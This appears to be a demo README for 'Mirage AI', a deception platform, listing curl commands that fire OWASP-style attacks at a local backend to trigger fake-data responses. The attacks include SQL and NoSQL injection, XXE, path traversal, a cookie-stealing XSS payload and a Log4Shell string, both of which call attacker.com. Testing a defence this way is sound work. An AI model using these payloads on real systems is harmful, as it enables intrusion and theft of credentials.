# Mirage AI — Attack Scripts & Demo

> Run these to simulate real attacks against the platform from Postman, curl, or any HTTP client.
> The backend will detect them, activate Mirage Mode, and serve fake data.

---

## Setup — Start Backend First

```bash
cd backend && npm run dev
# Backend runs on http://localhost:5000
```

---

## 1. Seed Admin + Login

```bash
# Create admin account
curl -X POST http://localhost:5000/api/auth/seed-admin

# Login (save the token)
curl -X POST http://localhost:5000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": "mirage2024"}'
```

---

## 2. A01 — SQL Injection

```bash
# Classic SQL injection
curl "http://localhost:5000/api/users?id=1' OR '1'='1"

# UNION SELECT attack
curl "http://localhost:5000/api/data?query=1 UNION SELECT username,password FROM users--"

# NoSQL injection
curl -X POST http://localhost:5000/api/users/login \
  -H "Content-Type: application/json" \
  -d '{"username": {"$gt": ""}, "password": {"$gt": ""}}'
```

**Expected Response:** Fake database dump with 5000-record preview ✨

---

## 3. A02 — Broken Authentication Brute Force

```bash
# Repeated login with common passwords
for i in 1 2 3 4 5; do
  curl -X POST http://localhost:5000/api/auth/login \
    -H "Content-Type: application/json" \
    -d '{"username": "admin", "password": "admin123"}'
done

# Password bypass
curl -X POST http://localhost:5000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": "' OR 1=1--"}'
```

---

## 4. A03 — Sensitive Data Exposure

```bash
# Try to dump all users
curl "http://localhost:5000/api/users/all"

# Banking export
curl "http://localhost:5000/api/export?type=banking&dump=database"

# Credit card fishing
curl "http://localhost:5000/api/users?fields=credit_card,ssn,password"
```

**Expected:** Returns 5000 fake banking records with realistic (but fake) SSNs, credit cards ✨

---

## 5. A04 — XXE Injection

```bash
curl -X POST http://localhost:5000/api/parse \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<data>&xxe;</data>'
```

**Expected:** Fake /etc/passwd contents ✨

---

## 6. A05 — Path Traversal / Broken Access Control

```bash
# Directory traversal
curl "http://localhost:5000/api/../../../etc/passwd"
curl "http://localhost:5000/api/..%2F..%2F..%2Fetc%2Fpasswd"

# Admin privilege escalation
curl -X GET http://localhost:5000/api/admin/users \
  -H "X-Role: admin" \
  -H "isAdmin: true"
```

---

## 7. A06 — Security Misconfiguration

```bash
# Environment variable leak
curl http://localhost:5000/api/.env
curl http://localhost:5000/api/config

# Debug mode
curl "http://localhost:5000/api/phpinfo"
curl "http://localhost:5000/api/actuator/env"
```

**Expected:** Fake AWS keys, DB passwords, Stripe keys ✨

---

## 8. A07 — Cross-Site Scripting (XSS)

```bash
# Reflected XSS
curl "http://localhost:5000/api/search?q=<script>alert(document.cookie)</script>"

# DOM XSS
curl -X POST http://localhost:5000/api/comments \
  -H "Content-Type: application/json" \
  -d '{"text": "<img src=x onerror=alert(1)>", "name": "Hacker"}'

# Cookie stealer
curl "http://localhost:5000/api/users?name=<script>document.location='http://attacker.com?c='+document.cookie</script>"
```

---

## 9. A08 — Insecure Deserialization

```bash
# Java serialized payload
curl -X POST http://localhost:5000/api/deserialize \
  -H "Content-Type: application/octet-stream" \
  -d 'rO0ABXNyABdqYXZhLnV0aWwuUHJpb3JpdHlRdWV1ZQ=='

# PHP object injection
curl -X POST http://localhost:5000/api/load \
  -H "Content-Type: application/json" \
  -d '{"data": "O:8:\"stdClass\":1:{s:4:\"exec\";s:2:\"id\";}"}'
```

---

## 10. A09 — Log4j / Known Vulnerability

```bash
# Log4Shell
curl -H 'X-Api-Version: ${jndi:ldap://attacker.com/exploit}' \
  http://localhost:5000/api/version

# Git exposure
curl http://localhost:5000/.git/HEAD

# WordPress admin
curl http://localhost:5000/wp-admin/
curl http://localhost:5000/wp-login.php
```

---

## 11. Full Simulation (all 10 attacks at once)

```bash
curl -X POST http://localhost:5000/api/mirage/simulate-all \
  -H "Content-Type: application/json" \
  -d '{"simulatedIp": "192.168.1.100"}'
```

---

## 12. Download Fake Data (for demo "stolen file" reveal)

```bash
# Banking records (fake)
curl "http://localhost:5000/api/mirage/export/banking?count=5000" -o stolen_banking.csv

# User dump (fake)
curl "http://localhost:5000/api/mirage/export/users?count=5000" -o stolen_users.csv
```

> 🎭 Open these files — they look completely real.
> Then go to the React dashboard and click "Reveal" — watch the audience react!
